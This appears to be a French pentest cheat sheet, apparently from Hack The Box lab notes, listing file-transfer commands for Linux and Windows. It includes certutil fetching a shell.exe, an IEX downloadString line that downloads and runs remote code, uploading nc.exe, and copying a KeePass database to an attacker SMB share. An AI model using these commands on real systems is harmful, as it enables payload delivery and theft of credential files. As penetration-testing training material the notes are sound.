---
icon: folder-tree
---

# Transfert de fichiers

## Transfert de fichiers Linux

### `Wget`

```bash
python3 -m http.server 8000
wget http://10.10.11.1:8000/fichier.pdf
```

### **`Curl:`**

```bash
python3 -m http.server 1234
curl -O http://10.10.11.25:1234/file.pdf
```

### `Netcat`

```bash
nc -lvp 4444 > fichier.pdf
cat fichier.pdf | nc 10.10.11.25 4444
```

### `Scp:`

Depuis le serveur source :

```bash
scp /chemin/vers/fichier utilisateur@10.10.11.25:/chemin/de/destination
```

Depuis le serveur destination :

```bash
scp utilisateur@10.10.11.1:/chemin/vers/fichier /chemin/de/destination
```

## Transfert de fichiers Windows

### `Certutil`

```powershell
python3 -m http.server 80
certutil.exe -f -urlcache -split http://10.10.10.10/shell.exe
```

### `Invoke-WebRequest`

```powershell
python3 -m http.server 80
Invoke-WebRequest -Uri "http://10.10.10.10/file.exe" -OutFile "file.exe"
```

### `IEX (Invoke-Expression)`

```powershell
python3 -m http.server 80
IEX(New-object Net.WebClient).downloadString('http://10.10.10.10/file')
```

### `Upload Fichier`

Il faut s'assurer que le fichier se trouve dans le répertoire approprié pour être accessible par le serveur. Utilisez la commande suivante pour effectuer l'upload

```bash
upload /home/jordan/Desktop/htb/return/content/nc.exe
```

### `Partage de fichiers SMB`

```bash
smbserver.py share $(pwd) -smb2support
```

Accédez ensuite à votre partage SMB à l'adresse suivante :

```powershell
copy \\10.10.10.10\share\file
```

## Transfert de fichiers Windows vers Linux

Nous créons un serveur SMB depuis notre machine Linux pour transférer le fichier. Pour cela, nous utilisons `smbserver.py` :

```bash
smbserver.py share $(pwd) -smb2support
```

**Transfert depuis Windows**\
Depuis la machine Windows, nous copions le fichier vers notre machine hôte :

```powershell
copy C:\Users\kohsuke\Documents\CEH.kdbx \\10.10.14.9\share\
```

<figure><img src="../.gitbook/assets/image (895).png" alt=""><figcaption></figcaption></figure>
